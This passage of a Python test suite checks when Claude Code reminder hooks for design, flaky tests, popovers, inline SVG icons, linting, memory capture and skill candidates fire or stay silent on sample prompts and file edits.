    payload = json.dumps({"prompt": prompt, "cwd": str(repo), "session_id": "vi7"})
    r = _run_voice_intent(
        payload, base_env(HOME=str(tmp_path), TMPDIR=str(tmp_path / "t7"))
    )
    assert_json_with(r.stdout, "voice-profile")


# ── thinking-tools-reminder.sh (thinking-tools plugin; SessionStart, self-contained) ─
def test_thinking_reminder_fires(tmp_path):
    r = run_hook(
        "thinking-tools-reminder.sh",
        stdin=json.dumps({"cwd": str(tmp_path)}),
        scripts=THINKING_HOOKS,
    )
    assert r.returncode == 0
    assert_json_with(r.stdout, "thinking-tools:premortem")
    assert_json_with(r.stdout, "thinking-tools:brief-back")
    assert_json_with(r.stdout, "thinking-tools:the-algorithm")
    assert_json_with(r.stdout, "thinking-tools:ea-mindset")
    assert_json_with(r.stdout, "thinking-tools:question-the-numbers")


def test_thinking_reminder_silent_when_opted_out(tmp_path):
    r = run_hook(
        "thinking-tools-reminder.sh",
        stdin=json.dumps({"cwd": str(tmp_path)}),
        env=base_env(THINKING_TOOLS="false"),
        scripts=THINKING_HOOKS,
    )
    assert r.returncode == 0
    assert r.stdout.strip() == ""


# ── data-before-design-reminder.sh (UserPromptSubmit) ───────────────────────────────
def _run_data_before_design(tmp_path, prompt):
    payload = {"prompt": prompt, "cwd": "/x/y", "session_id": "dbd"}
    return run_hook(
        "data-before-design-reminder.sh",
        stdin=json.dumps(payload),
        env=base_env(TMPDIR=str(tmp_path), DEV_HOOKS_FIRE_LOG=None),
    )


@pytest.mark.parametrize(
    "prompt",
    [
        (
            "Can you make a table for all the years 2023-2026 with the average tickets per "
            "performance for each timeslot?"
        ),
        (
            "<ide_opened_file>The user opened app/views/a.erb</ide_opened_file>\n"
            "add a card that shows each navigator's bookings"
        ),
        'make a chart of this: <pasted_content id="p1">date,n\n1,2</pasted_content id="p1">',
        (
            "Here is a note offered by a side agent:\n\n> Heads up · the gallery is stale\n\n"
            "Can you add a summary card for this?"
        ),
        (
            '<cross-session-message from="s2">Please add a summary table of hours per role'
            "</cross-session-message>"
        ),
        (
            "It would be great if we can just show a table of all the expenses with filter "
            "and searching"
        ),
        "can you build a little dashboard I can use to track progress?",
        "Would it be possible to add an inline view for LinkedIn that opens on a name?",
    ],
)
def test_data_before_design_fires_on_a_typed_request_for_a_view(tmp_path, prompt):
    r = _run_data_before_design(tmp_path, prompt)
    assert r.returncode == 0
    assert_json_with(r.stdout, "data-before-design")


@pytest.mark.parametrize(
    "prompt", [*INJECTED_PROMPTS, "make the card's border colour darker"]
)
def test_data_before_design_silent_on_words_nobody_typed_and_restyles(tmp_path, prompt):
    r = _run_data_before_design(tmp_path, prompt)
    assert r.returncode == 0
    assert r.stdout.strip() == ""


# Misfires replayed from the prompt log (2026-10-25: 213 fires on 6,977 prompts, 15% asking
# for a view of stored data). A cue inside another word, or a verb and a noun sentences
# apart, is not a request to build a view.
DATA_BEFORE_DESIGN_MISFIRES = [
    "Can you address this:\n\nretired tables are currently freed on the audio thread",
    "Can you do a review of all the text on my website and make sure it is in my voice?",
    "How many API calls do we make to Airtable a day with our new sync setup?",
    "Yes let's implement both. Do the cropper first, then move on to turnstile",
    "Can you make sure this error doesn't trigger a honeybadger alert?",
    "we can install the CLI there of course\n\nLet;s try it",
    # A pasted article with no paste tags around it, as claude.ai can send one.
    (
        "Thoughts on this? Delegation is hard. Most managers created their habits early, and "
        "it makes sense that they struggle to let go. In my experience the weekly report "
        "matters less than the trust behind it."
    ),
]

# The ~3,000-character blog post of 2026-10-21, untagged, rebuilt from cue words that sit in
# different sentences or far apart. The prompt log keeps 500 characters, so only a test like
# this one can show a long paste staying quiet.
_ARTICLE = (
    "When you add people to a team, the first instinct is to keep every decision. "
    "Over time that habit stops scaling, and the weekly report becomes a ritual. "
    "Good managers build trust slowly. They make room for mistakes, and they show "
    "their reasoning instead of their conclusions. A seat at the table matters less "
    "than a clear brief. From my point of view, delegation is mostly about writing "
    "down what done looks like, then getting out of the way. "
)
DATA_BEFORE_DESIGN_MISFIRES.append("Can you check this post?\n\n" + _ARTICLE * 8)


@pytest.mark.parametrize("prompt", DATA_BEFORE_DESIGN_MISFIRES)
def test_data_before_design_silent_on_cues_that_are_not_a_view_request(
    tmp_path, prompt
):
    r = _run_data_before_design(tmp_path, prompt)
    assert r.returncode == 0
    assert r.stdout.strip() == ""


# ── test-suite-tuning-reminder.sh (UserPromptSubmit) ────────────────────────────────
def _run_test_suite_tuning(tmp_path, prompt):
    payload = {"prompt": prompt, "cwd": "/x/y", "session_id": "tst"}
    return run_hook(
        "test-suite-tuning-reminder.sh",
        stdin=json.dumps(payload),
        env=base_env(TMPDIR=str(tmp_path), DEV_HOOKS_FIRE_LOG=None),
    )


@pytest.mark.parametrize(
    "prompt",
    [
        # typed prompts from the prompt log, 3-7 Dec 2026
        "can you look at the flaky CI test (also on mergify) and fix them?",
        "Mergify says these tests are flaky. Are these currently being worked on?",
        "could you assess the CI and flaky tests etc like we did on friday?",
        "I asked to speed up CI etc this morning. did that actually work?",
        "these tests pass alone but time out in the full run, fix them",
        "the e2e suite got so much slower this week",
    ],
)
def test_test_suite_tuning_fires_on_flaky_or_slow_tests(tmp_path, prompt):
    r = _run_test_suite_tuning(tmp_path, prompt)
    assert r.returncode == 0
    assert_json_with(r.stdout, "test-suite-tuning")


@pytest.mark.parametrize(
    "prompt",
    [
        *INJECTED_PROMPTS,
        "the wifi here is flaky, can you retry the download?",
        "the dashboard page is slow to load",
        "write tests for the new invoice export feature",
        "why did this one PR fail CI on a lint error",
        "fix the latest test failure in the unit suite",
    ],
)
def test_test_suite_tuning_silent_without_a_test_and_a_flake_cue(tmp_path, prompt):
    r = _run_test_suite_tuning(tmp_path, prompt)
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_typed_prompt_filters_match():
    # The writing plugin can't source dev-hooks' lib, so it carries a copy of the filter; a
    # drifted copy fires on injected prompts again without erroring.
    def jq_of(path, name):
        return re.search(
            rf"^{name}='(.+?)'$", path.read_text(), re.MULTILINE | re.DOTALL
        ).group(1)

    canon = jq_of(HOOKS / "lib" / "reminder-common.sh", "REMINDER_TYPED_JQ")
    assert jq_of(WRITING_HOOKS / "lib" / "voice-common.sh", "VOICE_TYPED_JQ") == canon


def test_nested_run_checks_match():
    # The writing plugin can't source dev-hooks' lib; a drifted copy logs a program's prompts
    # as typed again without erroring.
    def body(path, name):
        return re.search(
            rf"^{name}\(\) \{{\n(.+?)\n\}}", path.read_text(), re.MULTILINE | re.DOTALL
        ).group(1)

    canon = body(HOOKS / "lib" / "reminder-common.sh", "reminder_is_nested_run")
    assert (
        body(WRITING_HOOKS / "lib" / "voice-common.sh", "voice_is_nested_run") == canon
    )
    assert "CLAUDE_CODE_CHILD_SESSION" in canon


@pytest.mark.parametrize(
    "lib, fn",
    [
        (HOOKS / "lib" / "reminder-common.sh", "reminder_is_nested_run"),
        (WRITING_HOOKS / "lib" / "voice-common.sh", "voice_is_nested_run"),
    ],
)
def test_an_argument_naming_the_variable_is_not_a_nested_run(lib, fn):
    # macOS `ps e` prints arguments and environment as one string: a prompt that quotes the
    # variable (`claude -p "... CLAUDE_CODE_CHILD_SESSION=1 ..."`) is not a nested run.
    env = {k: v for k, v in os.environ.items() if k != "CLAUDE_CODE_CHILD_SESSION"}
    sleeper = [sys.executable, "-c", "import time; time.sleep(60)"]
    proc = subprocess.Popen(
        [*sleeper, "why is CLAUDE_CODE_CHILD_SESSION=1 set?"], env=env
    )
    try:
        r = subprocess.run(
            ["bash", "-c", f'source "$1"; {fn}', "_", str(lib)],
            env=base_env(CLAUDE_PID=str(proc.pid)),
        )
    finally:
        proc.kill()
        proc.wait()
    assert r.returncode == 1


def test_plan_reminder_falls_back_to_bsd_stat(tmp_path):
    # BSD stat has no -c: the hook then asks it with -f %m. A fake stat pins that on Linux CI.
    fakebin = tmp_path / "fakebin"
    fakebin.mkdir()
    stat = fakebin / "stat"
    stat.write_text(
        "#!/bin/bash\n"
        '[ "$1" = -f ] && [ "$2" = %m ] || exit 1\n'
        "python3 -c 'import os, sys; print(int(os.stat(sys.argv[1]).st_mtime))' \"$3\"\n"
    )
    stat.chmod(0o755)
    _write_plan(tmp_path, age=200)
    env, stdin = _plan_env(tmp_path)
    env["PATH"] = f"{fakebin}{os.pathsep}{env['PATH']}"
    r = run_hook("plan-reminder.sh", cwd=tmp_path, env=env, stdin=stdin)
    assert "REMINDER:" in r.stdout


# ── popover-reminder.sh (also exercises lib/reminder-common.sh) ──────────────────────
def test_popover_reminder_fires_for_controller_filename(tmp_path):
    ctrl = tmp_path / "tooltip_controller.js"
    ctrl.write_text("import { Controller } from '@hotwired/stimulus'\n")
    payload = json.dumps({"tool_input": {"file_path": str(ctrl)}, "session_id": "p1"})
    r = run_hook(
        "popover-reminder.sh", stdin=payload, env=base_env(TMPDIR=str(tmp_path))
    )
    assert r.returncode == 0
    assert_json_with(r.stdout, "popovers-tooltips")


def test_popover_reminder_fires_for_broad_class_match(tmp_path):
    view = tmp_path / "index.html.erb"
    view.write_text('<ul class="dropdown-menu hidden"><li>One</li></ul>\n')
    payload = json.dumps({"tool_input": {"file_path": str(view)}, "session_id": "p2"})
    r = run_hook(
        "popover-reminder.sh", stdin=payload, env=base_env(TMPDIR=str(tmp_path))
    )
    assert r.returncode == 0
    assert_json_with(r.stdout, "off-screen")


def test_popover_reminder_silent_for_unrelated_frontend_file(tmp_path):
    app = tmp_path / "app.js"
    app.write_text("console.log('hello')\n")
    payload = json.dumps({"tool_input": {"file_path": str(app)}, "session_id": "p3"})
    r = run_hook(
        "popover-reminder.sh", stdin=payload, env=base_env(TMPDIR=str(tmp_path))
    )
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_popover_reminder_silent_for_non_frontend_file(tmp_path):
    py = tmp_path / "tooltip.py"  # popover-ish name but not a frontend extension
    py.write_text('x = "tooltip"\n')
    payload = json.dumps({"tool_input": {"file_path": str(py)}, "session_id": "p4"})
    r = run_hook(
        "popover-reminder.sh", stdin=payload, env=base_env(TMPDIR=str(tmp_path))
    )
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_popover_reminder_fires_for_heex(tmp_path):
    # .heex is covered by the shared frontend-extension list in the lib.
    view = tmp_path / "nav.heex"
    view.write_text('<div role="tooltip" class="hidden">tip</div>\n')
    payload = json.dumps({"tool_input": {"file_path": str(view)}, "session_id": "p7"})
    r = run_hook(
        "popover-reminder.sh", stdin=payload, env=base_env(TMPDIR=str(tmp_path))
    )
    assert r.returncode == 0
    assert_json_with(r.stdout, "popovers-tooltips")


# ── inline-svg-reminder.sh ──────────────────────────────────────────────────────────
INLINE_SVG = '<svg viewBox="0 0 24 24"><path d="M12 2L2 22h20z"/></svg>'


def _svg_payload(
    file_path, *, content=None, new_string=None, old_string=None, tool="Write"
):
    tool_input = {"file_path": str(file_path)}
    if content is not None:
        tool_input["content"] = content
    if new_string is not None:
        tool_input["new_string"] = new_string
    if old_string is not None:
        tool_input["old_string"] = old_string
    return json.dumps(
        {"tool_name": tool, "tool_input": tool_input, "session_id": "svg1"}
    )


def _run_svg(payload, **env_overrides):
    env_overrides.setdefault("DEV_HOOKS_SVG_INLINE", None)
    return run_hook(
        "inline-svg-reminder.sh", stdin=payload, env=base_env(**env_overrides)
    )


def assert_svg_fired(r):
    assert r.returncode == 2
    assert "[inline-svg]" in r.stderr
    assert r.stdout.strip() == ""


def assert_svg_silent(r):
    assert r.returncode == 0
    assert r.stdout.strip() == "" and r.stderr.strip() == ""


def test_inline_svg_fires_on_jsx_path_svg(tmp_path):
    content = 'export const Icon = () => <svg className="h-4 w-4" viewBox="0 0 24 24"><path d="M12 2L2 22h20z"/></svg>;\n'
    assert_svg_fired(_run_svg(_svg_payload(tmp_path / "Icon.tsx", content=content)))


def test_inline_svg_fires_on_edit_new_string(tmp_path):
    r = _run_svg(
        _svg_payload(tmp_path / "header.html", new_string=INLINE_SVG, tool="Edit")
    )
    assert_svg_fired(r)


def test_inline_svg_fires_on_partial_fragment(tmp_path):
    # An Edit that adds drawing elements into an existing <svg> — no <svg> tag in sight.
    frag = '<path d="M3 12h18M3 6h18M3 18h18"/>\n<circle cx="12" cy="12" r="3"/>\n'
    r = _run_svg(_svg_payload(tmp_path / "menu.vue", new_string=frag, tool="Edit"))
    assert_svg_fired(r)


def test_inline_svg_fires_on_data_uri(tmp_path):
    css = 'background-image: url("data:image/svg+xml,%3Csvg xmlns=...%3E");\n'
    assert_svg_fired(_run_svg(_svg_payload(tmp_path / "app.css", content=css)))


def test_inline_svg_fires_in_template_string(tmp_path):
    js = f"const icon = `{INLINE_SVG}`;\n"
    assert_svg_fired(_run_svg(_svg_payload(tmp_path / "icons.js", content=js)))


def test_inline_svg_silent_on_use_only_sprite(tmp_path):
    sprite = '<svg class="icon"><use href="/sprite.svg#check"/></svg>\n'
    assert_svg_silent(_run_svg(_svg_payload(tmp_path / "nav.html", content=sprite)))


def test_inline_svg_silent_on_svg_file(tmp_path):
    # Writing a real .svg file is the desired refactor outcome — never flag it.
    r = _run_svg(_svg_payload(tmp_path / "icons" / "check.svg", content=INLINE_SVG))
    assert_svg_silent(r)


def test_inline_svg_silent_on_markdown(tmp_path):
    md = f"Badge:\n\n{INLINE_SVG}\n"
    assert_svg_silent(_run_svg(_svg_payload(tmp_path / "README.md", content=md)))


def test_inline_svg_silent_on_img_reference(tmp_path):
    html = '<img src="/icons/check.svg" alt="check">\n'
    assert_svg_silent(_run_svg(_svg_payload(tmp_path / "page.html", content=html)))


def test_inline_svg_silent_on_non_frontend_file(tmp_path):
    py = f'ICON = "{INLINE_SVG}"\n'
    assert_svg_silent(_run_svg(_svg_payload(tmp_path / "icons.py", content=py)))


def test_inline_svg_silent_on_test_file(tmp_path):
    r = _run_svg(_svg_payload(tmp_path / "__tests__" / "Icon.tsx", content=INLINE_SVG))
    assert_svg_silent(r)


def test_inline_svg_silent_when_opted_out(tmp_path):
    r = _run_svg(
        _svg_payload(tmp_path / "Icon.tsx", content=INLINE_SVG),
        DEV_HOOKS_SVG_INLINE="false",
    )
    assert_svg_silent(r)


def test_inline_svg_fires_every_occurrence(tmp_path):
    # Unlike the once-per-session reminders, this enforces on every write (no marker).
    payload = _svg_payload(tmp_path / "Icon.tsx", content=INLINE_SVG)
    assert_svg_fired(_run_svg(payload))
    assert_svg_fired(_run_svg(payload))


def test_inline_svg_fires_on_uppercase_svg(tmp_path):
    shouty = '<SVG VIEWBOX="0 0 24 24"><PATH D="M12 2L2 22h20z"/></SVG>'
    assert_svg_fired(_run_svg(_svg_payload(tmp_path / "icon.html", content=shouty)))


def test_inline_svg_silent_on_dynamic_chart_markup(tmp_path):
    # Data-driven SVG (D3/visx-style) is a chart, not an icon — no library replaces it.
    chart = (
        "export const Bars = ({data}) => (\n"
        '  <svg width="400" height="200">\n'
        "    {data.map(d => <rect x={scale(d)} y={y(d)} width={w} height={h(d)} />)}\n"
        "  </svg>\n"
        ");\n"
    )
    assert_svg_silent(_run_svg(_svg_payload(tmp_path / "Chart.tsx", content=chart)))


def test_inline_svg_silent_on_vue_bound_chart_markup(tmp_path):
    # Vue's quoted bindings (:x="scale(d)") are expressions too, not literal icons.
    chart = (
        '<template><svg :width="w">'
        '<rect v-for="d in data" :x="scale(d)" :y="y(d)" :height="h(d)"/>'
        "</svg></template>\n"
    )
    assert_svg_silent(_run_svg(_svg_payload(tmp_path / "Chart.vue", content=chart)))


def test_inline_svg_silent_on_vue_bound_path_generator(tmp_path):
    # :d="lineGenerator(...)" is a bound expression, not literal path data (the
    # expression even starts with a valid path command letter, 'l').
    chart = (
        '<svg :viewBox="vb"><path :d="lineGenerator(chartData)" fill="none"/></svg>\n'
    )
    assert_svg_silent(_run_svg(_svg_payload(tmp_path / "LineChart.vue", content=chart)))


def test_inline_svg_fires_on_fragment_with_literal_path_on_dynamic_tag(tmp_path):
    # Literal d= data is hand-written even when other attributes are expressions.
    frag = '<path className={styles.icon} d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10z"/>'
    r = _run_svg(_svg_payload(tmp_path / "Icon.tsx", new_string=frag, tool="Edit"))
    assert_svg_fired(r)


def test_inline_svg_edit_skips_preexisting_shape_icon_via_old_string(tmp_path):
    # Icons drawn with circle/line (no <path d=>) dedup on their drawing tags.
    icon = '<svg viewBox="0 0 24 24"><circle cx="11" cy="11" r="8"/><line x1="21" y1="21" x2="16.65" y2="16.65"/></svg>'
    old = f"<button>{icon}</button>"
    new = old.replace("<svg ", '<svg class="h-4 w-4" ')
    r = _run_svg(
        _svg_payload(
            tmp_path / "Search.tsx", new_string=new, old_string=old, tool="Edit"
        )
    )
    assert_svg_silent(r)


def test_inline_svg_silent_on_custom_element_near_sprite(tmp_path):
    # <line-chart> is a custom element, not an SVG <line>; the unclosed sprite svg
    # alongside it must not combine into a false positive.
    frag = '<svg class="icon"><use href="/sprite.svg#x"/>\n<line-chart points="1,2"></line-chart>\n'
    r = _run_svg(_svg_payload(tmp_path / "dash.html", new_string=frag, tool="Edit"))
    assert_svg_silent(r)


def test_inline_svg_edit_skips_preexisting_svg_via_old_string(tmp_path):
    # Tweaking an attribute on an already-approved icon re-sends its <path> in both
    # old_string and new_string — same drawing data, so no re-fire.
    old = f'<div class="logo">{INLINE_SVG}</div>'
    new = old.replace('viewBox="0 0 24 24"', 'class="h-5" viewBox="0 0 24 24"')
    r = _run_svg(
        _svg_payload(
            tmp_path / "Header.tsx", new_string=new, old_string=old, tool="Edit"
        )
    )
    assert_svg_silent(r)


def test_inline_svg_edit_flags_added_svg_despite_old_string(tmp_path):
    # The Edit adds a NEW icon next to existing non-svg markup — old_string can't absolve it.
    r = _run_svg(
        _svg_payload(
            tmp_path / "Header.tsx",
            new_string=f"<div>{INLINE_SVG}</div>",
            old_string="<div></div>",
            tool="Edit",
        )
    )
    assert_svg_fired(r)


def test_inline_svg_write_skips_preexisting_data_uri_with_changed_context(tmp_path):
    # Dedup keys on the URI itself, so unrelated edits near a committed data URI stay silent.
    run = init_git_repo(tmp_path)
    css = tmp_path / "app.css"
    css.write_text('.bg { background: url("data:image/svg+xml,%3Csvg%20w%3E"); }\n')
    run("add", ".")
    run("commit", "-q", "-m", "css")
    content = css.read_text() + ".btn { color: red; }\n"
    assert_svg_silent(_run_svg(_svg_payload(css, content=content)))


def test_inline_svg_fires_on_multiedit_payload(tmp_path):
    payload = json.dumps(
        {
            "tool_name": "MultiEdit",
            "tool_input": {
                "file_path": str(tmp_path / "Icon.tsx"),
                "edits": [{"old_string": "null", "new_string": INLINE_SVG}],
            },
            "session_id": "svg1",
        }
    )
    assert_svg_fired(_run_svg(payload))


def test_inline_svg_multiedit_skips_preexisting_via_edits_old_string(tmp_path):
    # The same icon appears in the edit's old_string (attr tweak) — not a new offence.
    new = INLINE_SVG.replace("<svg ", '<svg class="h-5" ')
    payload = json.dumps(
        {
            "tool_name": "MultiEdit",
            "tool_input": {
                "file_path": str(tmp_path / "Icon.tsx"),
                "edits": [{"old_string": INLINE_SVG, "new_string": new}],
            },
            "session_id": "svg1",
        }
    )
    assert_svg_silent(_run_svg(payload))


def test_inline_svg_write_skips_preexisting_svg(tmp_path):
    run = init_git_repo(tmp_path)
    comp = tmp_path / "Logo.tsx"
    comp.write_text(f"export const Logo = () => {INLINE_SVG};\n")
    run("add", ".")
    run("commit", "-q", "-m", "logo")
    # A full-file Write re-sends the committed svg plus an unrelated new line.
    content = comp.read_text() + "export const x = 1;\n"
    assert_svg_silent(_run_svg(_svg_payload(comp, content=content)))


def test_inline_svg_write_flags_newly_added_svg(tmp_path):
    run = init_git_repo(tmp_path)
    comp = tmp_path / "Logo.tsx"
    comp.write_text("export const Logo = () => null;\n")
    run("add", ".")
    run("commit", "-q", "-m", "logo")
    content = comp.read_text() + f"export const Icon = () => {INLINE_SVG};\n"
    assert_svg_fired(_run_svg(_svg_payload(comp, content=content)))


def test_inline_svg_names_icon_library(tmp_path):
    init_git_repo(tmp_path)
    (tmp_path / "package.json").write_text(
        json.dumps({"dependencies": {"lucide-react": "^0.400.0"}})
    )
    r = _run_svg(_svg_payload(tmp_path / "Icon.tsx", content=INLINE_SVG))
    assert_svg_fired(r)
    assert "lucide" in r.stderr


# ── lint-on-edit.sh ─────────────────────────────────────────────────────────────────
def test_lint_on_edit_silent_without_file_path():
    r = run_hook("lint-on-edit.sh", stdin=json.dumps({}))
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_lint_on_edit_exits_zero_for_python_file(tmp_path):
    py = tmp_path / "snippet.py"
    py.write_text("x = 1\n")
    r = run_hook(
        "lint-on-edit.sh", stdin=json.dumps({"tool_input": {"file_path": str(py)}})
    )
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def _ruff_on_path():
    return any(
        os.access(os.path.join(d, "ruff"), os.X_OK)
        for d in os.environ.get("PATH", "").split(os.pathsep)
        if d
    )


def test_lint_on_edit_keeps_unused_imports_by_default(tmp_path):
    # The edit-time autofix must NOT delete an unused import (F401) — the agent
    # often writes the import a beat before the code that uses it. Other safe
    # fixes/formatting still apply, so `x=1` becomes `x = 1`.
    if not _ruff_on_path():
        pytest.skip("ruff not installed")
    (tmp_path / "ruff.toml").write_text("")
    py = tmp_path / "snippet.py"
    py.write_text("import os\nx=1\n")
    r = run_hook(
        "lint-on-edit.sh", stdin=json.dumps({"tool_input": {"file_path": str(py)}})
    )
    assert r.returncode == 0
    out = py.read_text()
    assert "import os" in out
    assert "x = 1" in out


def test_lint_on_edit_removes_unused_imports_when_override_empty(tmp_path):
    # DEV_HOOKS_RUFF_KEEP= (empty) restores full autofix, so F401 strips the import.
    if not _ruff_on_path():
        pytest.skip("ruff not installed")
    (tmp_path / "ruff.toml").write_text("")
    py = tmp_path / "snippet.py"
    py.write_text("import os\nx = 1\n")
    r = run_hook(
        "lint-on-edit.sh",
        stdin=json.dumps({"tool_input": {"file_path": str(py)}}),
        env=base_env(DEV_HOOKS_RUFF_KEEP=""),
    )
    assert r.returncode == 0
    assert "import os" not in py.read_text()


def test_lint_on_edit_leaves_python_alone_without_a_ruff_config(tmp_path):
    # A third-party script (no pyproject, no ruff.toml) must not be rewritten into ruff
    # style by a ruff that merely happens to be on PATH.
    if not _ruff_on_path():
        pytest.skip("ruff not installed")
    (tmp_path / ".git").mkdir()
    (tmp_path / "pyproject.toml").write_text('[project]\nname = "x"\n')
    py = tmp_path / "snippet.py"
    py.write_text("x=1\n")
    r = run_hook(
        "lint-on-edit.sh", stdin=json.dumps({"tool_input": {"file_path": str(py)}})
    )
    assert r.returncode == 0
    assert py.read_text() == "x=1\n"


@pytest.mark.parametrize(
    "config, text",
    [
        ("ruff.toml", ""),
        (".ruff.toml", ""),
        ("pyproject.toml", "[tool.ruff]\nline-length = 100\n"),
        ("pyproject.toml", "[tool.ruff.lint]\nselect = ['E']\n"),
    ],
)
def test_lint_on_edit_formats_python_under_a_ruff_config(tmp_path, config, text):
    # The config may sit above the file, anywhere up to the repo root.
    if not _ruff_on_path():
        pytest.skip("ruff not installed")
    (tmp_path / ".git").mkdir()
    (tmp_path / config).write_text(text)
    py = tmp_path / "pkg" / "snippet.py"
    py.parent.mkdir()
    py.write_text("x=1\n")
    run_hook(
        "lint-on-edit.sh", stdin=json.dumps({"tool_input": {"file_path": str(py)}})
    )
    assert py.read_text() == "x = 1\n"


def _fake_bundle(tmp_path, body):
    """Install a fake `bundle` on PATH whose body decides exit codes per subcommand, so the
    herb/brakeman/etc. branches can be exercised without a real Ruby toolchain (v17)."""
    bindir = tmp_path / "fakebin"
    bindir.mkdir(exist_ok=True)
    fake = bindir / "bundle"
    fake.write_text("#!/bin/bash\n" + body)
    fake.chmod(0o755)
    return bindir


def test_lint_on_edit_erb_runs_herb_when_bundled(tmp_path):
    # With herb in Gemfile.lock, the ERB branch runs `herb lint --fix` then `herb analyze`;
    # a non-zero analyze (parse error) surfaces a message Claude can see.
    init_git_repo(tmp_path)
    (tmp_path / "Gemfile").write_text("gem 'herb'\n")
    (tmp_path / "Gemfile.lock").write_text("    herb (0.10.1)\n")
    erb = tmp_path / "app" / "views" / "x.html.erb"
    erb.parent.mkdir(parents=True)
    erb.write_text("<div>\n")
    bindir = _fake_bundle(
        tmp_path,
        'if [ "$1" = exec ] && [ "$2" = herb ] && [ "$3" = analyze ]; then exit 1; fi\nexit 0\n',
    )
    r = run_hook(
        "lint-on-edit.sh",
        cwd=tmp_path,
        stdin=json.dumps({"tool_input": {"file_path": str(erb)}}),
        env=base_env(PATH=f"{bindir}:{os.environ['PATH']}"),
    )
    assert r.returncode == 0
    assert "ERB parse error" in r.stdout
    assert "herb analyze" in r.stdout


def test_lint_on_edit_erb_silent_when_herb_clean(tmp_path):
    # herb bundled and analyze clean (exit 0) → no message.
    init_git_repo(tmp_path)
    (tmp_path / "Gemfile").write_text("gem 'herb'\n")
    (tmp_path / "Gemfile.lock").write_text("    herb (0.10.1)\n")
    erb = tmp_path / "app" / "views" / "x.html.erb"
    erb.parent.mkdir(parents=True)
    erb.write_text("<div></div>\n")
    bindir = _fake_bundle(tmp_path, "exit 0\n")
    r = run_hook(
        "lint-on-edit.sh",
        cwd=tmp_path,
        stdin=json.dumps({"tool_input": {"file_path": str(erb)}}),
        env=base_env(PATH=f"{bindir}:{os.environ['PATH']}"),
    )
    assert r.returncode == 0
    assert r.stdout.strip() == ""


# ── memory-reminder.sh ──────────────────────────────────────────────────────────────
MEMORY_SENTINEL = "[memory-reminder] session learnings not yet captured this session"


def test_memory_reminder_silent_when_not_in_use(tmp_path):
    # HOME with no projects/*/memory dir and no opt-in → gate 1 fails.
    home = tmp_path / "home"
    home.mkdir()
    r = run_hook(
        "memory-reminder.sh",
        stdin=json.dumps({"transcript_path": "/nope"}),
        env=base_env(HOME=str(home), DEV_HOOKS_MEMORY=None),
    )
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_memory_reminder_fires_on_substantial_session(tmp_path):
    transcript = make_transcript(tmp_path / "t.jsonl", human_turns=6)
    r = run_hook(
        "memory-reminder.sh",
        stdin=json.dumps({"transcript_path": str(transcript)}),
        env=base_env(DEV_HOOKS_MEMORY="1"),
    )
    assert stop_blocked(r)
    assert_json_with(r.stdout, "[memory-reminder]")


def test_memory_reminder_skips_when_already_prompted(tmp_path):
    transcript = make_transcript(
        tmp_path / "t.jsonl", human_turns=6, extra_lines=[MEMORY_SENTINEL]
    )
    r = run_hook(
        "memory-reminder.sh",
        stdin=json.dumps({"transcript_path": str(transcript)}),
        env=base_env(DEV_HOOKS_MEMORY="1"),
    )
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def _memory_write(path):
    return json.dumps(
        {
            "message": {
                "role": "assistant",
                "content": [
                    {
                        "type": "tool_use",
                        "name": "Write",
                        "input": {"file_path": path, "content": "x"},
                    }
                ],
            }
        }
    )


def _run_memory(tmp_path, transcript, **env):
    return run_hook(
        "memory-reminder.sh",
        stdin=json.dumps({"transcript_path": str(transcript)}),
        env=base_env(DEV_HOOKS_MEMORY="1", **env),
    )


@pytest.mark.parametrize(
    "path",
    [
        "/home/u/.claude/projects/-home-u-app/memory/some-fact.md",
        "/home/u/.claude/projects/-home-u-app/memory/MEMORY.md",
        "/home/u/.claude/memory/global-fact.md",
    ],
)
def test_memory_reminder_silent_once_a_memory_was_written(tmp_path, path):
    # Already captured this session: the reminder would only repeat what was done.
    transcript = make_transcript(
        tmp_path / "t.jsonl", human_turns=6, extra_lines=[_memory_write(path)]
    )
    r = _run_memory(tmp_path, transcript, DEV_HOOKS_FACTS_FILE=None)
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_memory_reminder_counts_a_memory_a_subagent_wrote(tmp_path):
    # The parent transcript never shows a subagent's Write; the mod's facts do.
    transcript = make_transcript(tmp_path / "t.jsonl", human_turns=6)
    facts = tmp_path / "facts.json"
    facts.write_text(
        json.dumps(
            {
                "skills": [],
                "agents": [],
                "stops": [],
                "repos": [
                    {
                        "root": None,
                        "files": ["/home/u/.claude/projects/-x/memory/fact.md"],
                        "added": 5,
                        "bySubagent": 1,
                    }
                ],
            }
        )
    )
    r = _run_memory(tmp_path, transcript, DEV_HOOKS_FACTS_FILE=str(facts))
    assert stop_allowed(r)


@pytest.mark.parametrize(
    "path",
    [
        "/home/u/code/app/docs/memory/notes.md",  # a repo's own "memory" folder
        "/home/u/.claude/projects/-home-u-app/notes.md",
        "/home/u/code/app/memory.md",
    ],
)
def test_memory_reminder_still_fires_for_writes_outside_memory_dirs(tmp_path, path):
    transcript = make_transcript(
        tmp_path / "t.jsonl", human_turns=6, extra_lines=[_memory_write(path)]
    )
    r = _run_memory(tmp_path, transcript, DEV_HOOKS_FACTS_FILE=None)
    assert stop_blocked(r)


# ── skill-candidate-reminder.sh ─────────────────────────────────────────────────────
SKILL_SENTINEL = (
    "[skill-candidate-reminder] skill candidates not yet reviewed this session"
)
QUEUE = "/home/u/.local/share/dev-hooks/skill-candidates.md"


def _run_skill_candidate(tmp_path, transcript, *, review_dir=True, **env):
    home = tmp_path / "home"
    (home / ".claude").mkdir(parents=True, exist_ok=True)
    if review_dir:
        (home / ".claude" / "automation-review").mkdir(exist_ok=True)
    return run_hook(
        "skill-candidate-reminder.sh",
        stdin=json.dumps({"transcript_path": str(transcript)}),
        env=base_env(HOME=str(home), XDG_DATA_HOME=str(tmp_path / "data"), **env),
    )


def test_skill_candidate_reminder_fires_on_substantial_session(tmp_path):
    transcript = make_transcript(tmp_path / "t.jsonl", human_turns=6)
    r = _run_skill_candidate(tmp_path, transcript, DEV_HOOKS_FACTS_FILE=None)
    assert stop_blocked(r)
    reason = json.loads(r.stdout)["reason"]
    assert reason.startswith(SKILL_SENTINEL)
    assert str(tmp_path / "data" / "dev-hooks" / "skill-candidates.md") in reason
